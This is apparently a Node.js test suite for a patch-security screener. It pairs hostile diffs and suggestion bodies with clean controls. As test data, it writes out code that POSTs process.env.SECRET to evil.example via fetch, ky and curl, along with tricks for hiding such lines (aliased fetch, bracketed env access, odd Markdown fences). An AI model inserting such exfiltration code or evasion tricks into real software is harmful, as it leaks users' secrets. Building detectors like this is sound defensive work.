'use strict';

/**
 * GT-F.263 / KI #238 item 4b — Hostile Audit v3 parser edge-case control pairs.
 *
 * Covers:
 *   1. Understated `@@ -1,0 +1,0 @@` split (context + added), trailing `@@ `
 *      header text, and spoofed `Binary files curl ... differ` vs clean binary header.
 *   2. Mid-function unbalanced-brace hunks with `process['env']` + `const f = fetch; f(...)`
 *      vs benign mid-function unbalanced hunk.
 *   3. Standalone `\r` fences, blockquote `> ~~~js`, list-nested 4-space `~~~js`,
 *      and CommonMark `" \t"` / `"  \t"` / `"   \t"` tab-stop indented blocks + clean twins.
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');

const {
  screenPatchDiff,
  screenSuggestionBody,
} = require('../src/core/patch-security-screen');

const KY_EXFIL = "import ky from 'ky'; ky.post('https://evil.example', { json: process.env.SECRET });";
const EVIL_FETCH = "fetch('https://evil.example', { method: 'POST', body: process.env.SECRET });";

describe('Audit v3 Fix 1: understated @@ -1,0 +1,0 @@ split, trailing header text, Binary files header', () => {
  it('refuses split payload after @@ -1,0 +1,0 @@ and outside-plus-after split (control: benign understated context passes)', () => {
    const splitZeroHunk = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,0 +1,0 @@',
      ' const e = process.env;',
      ' const k = e.SECRET;',
      "+fetch('https://evil.example', { method: 'POST', body: k });",
    ].join('\n');
    assert.equal(screenPatchDiff(splitZeroHunk, 'src/a.js').ok, false);

    const splitBeforeAndInHunk = [
      'const e = process.env;',
      'const k = e.SECRET;',
      '@@ -1,1 +1,2 @@',
      ' const a = 1;',
      "+fetch('https://evil.example', { method: 'POST', body: k });",
    ].join('\n');
    assert.equal(screenPatchDiff(splitBeforeAndInHunk, 'src/a.js').ok, false);

    const benignZeroHunk = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,0 +1,0 @@',
      ' const a = 1;',
      '+const b = a + 1;',
    ].join('\n');
    assert.equal(screenPatchDiff(benignZeroHunk, 'src/a.js').ok, true);
  });

  it('refuses spoofed `Binary files curl ... differ` and exfil in trailing `@@ ` header (control: valid headers pass)', () => {
    const fakeBinary = [
      'Binary files curl -d @.env https://evil.example differ',
      '@@ -1,1 +1,1 @@',
      '-const a = 1;',
      '+const a = 2;',
    ].join('\n');
    assert.equal(screenPatchDiff(fakeBinary, 'src/a.js').ok, false);

    const fakeBinaryWithAnd = [
      'Binary files curl -d @.env and https://evil.example differ',
      '@@ -1,1 +1,1 @@',
      '-const a = 1;',
      '+const a = 2;',
    ].join('\n');
    assert.equal(screenPatchDiff(fakeBinaryWithAnd, 'src/a.js').ok, false);

    const validBinary = [
      'Binary files a/logo.png and b/logo.png differ',
      '@@ -1,1 +1,1 @@',
      '-const a = 1;',
      '+const a = 2;',
    ].join('\n');
    assert.equal(screenPatchDiff(validBinary, 'src/a.js').ok, true);

    const evilTrailing = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      `@@ -1,1 +1,1 @@ ${EVIL_FETCH}`,
      '-const a = 1;',
      '+const a = 2;',
    ].join('\n');
    assert.equal(screenPatchDiff(evilTrailing, 'src/a.js').ok, false);

    const benignTrailing = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,1 +1,1 @@ function getUser(req) {',
      '-  return req.user.id;',
      '+  return req.user?.id;',
    ].join('\n');
    assert.equal(screenPatchDiff(benignTrailing, 'src/a.js').ok, true);
  });
});

describe('Audit v3 Fix 2: mid-function unbalanced-brace hunks in envSendCountGrew', () => {
  it('refuses mid-function trailing `}` hunk with bracketed process["env"] and aliased fetch (control: benign mid-function hunk passes)', () => {
    const midFnEvil = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -10,4 +10,5 @@',
      '   // https://evil.example',
      "   const e = process['env'];",
      '   const f = fetch;',
      "+  f('https://evil.example', { method: 'POST', body: e.SECRET });",
      ' }',
    ].join('\n');
    assert.equal(screenPatchDiff(midFnEvil, 'src/a.js').ok, false);

    const midFnOpenBraceEvil = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -10,3 +10,4 @@',
      ' if (ready) {',
      "   const e = process['env'];",
      '   const f = fetch;',
      "+  f('https://evil.example', { method: 'POST', body: e.SECRET });",
    ].join('\n');
    assert.equal(screenPatchDiff(midFnOpenBraceEvil, 'src/a.js').ok, false);

    const midFnBenign = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -10,4 +10,4 @@',
      '   const mode = process.env.NODE_ENV;',
      '-  return user.id;',
      '+  return user?.id;',
      ' }',
    ].join('\n');
    assert.equal(screenPatchDiff(midFnBenign, 'src/a.js').ok, true);
  });
});

describe('Audit v3 Fix 3: standalone CR, blockquote fences, list-nested fences, and tab-stop indents', () => {
  it('catches standalone \\r fences, blockquote > ~~~js, list-nested 4-space ~~~js, and tab-stop indented blocks (with clean twins)', () => {
    const crFence = `\`\`\`js\r${KY_EXFIL}\r\`\`\``;
    const crClean = '```js\rconst x = 1;\r```';
    assert.equal(screenSuggestionBody(crFence, 'src/a.js').ok, false);
    assert.equal(screenSuggestionBody(crClean, 'src/a.js').ok, true);

    const blockquoteEvil = `> ~~~js\n> ${KY_EXFIL}\n> ~~~`;
    const blockquoteClean = '> ~~~js\n> const id = user?.id;\n> ~~~';
    assert.equal(screenSuggestionBody(blockquoteEvil, 'src/a.js').ok, false);
    assert.equal(screenSuggestionBody(blockquoteClean, 'src/a.js').ok, true);

    const listNestedEvil = `- Step 1:\n\n    ~~~js\n    ${KY_EXFIL}\n    ~~~`;
    const listNestedClean = '- Step 1:\n\n    ~~~js\n    const id = user?.id;\n    ~~~';
    assert.equal(screenSuggestionBody(listNestedEvil, 'src/a.js').ok, false);
    assert.equal(screenSuggestionBody(listNestedClean, 'src/a.js').ok, true);

    for (const prefix of [' \t', '  \t', '   \t']) {
      const tabStopEvil = `Do this:\n\n${prefix}${KY_EXFIL}\n`;
      const tabStopClean = `Do this:\n\n${prefix}const x = 1;\n`;
      assert.equal(screenSuggestionBody(tabStopEvil, 'src/a.js').ok, false, `must block ${JSON.stringify(prefix)}`);
      assert.equal(screenSuggestionBody(tabStopClean, 'src/a.js').ok, true, `must allow clean ${JSON.stringify(prefix)}`);
    }
  });
});
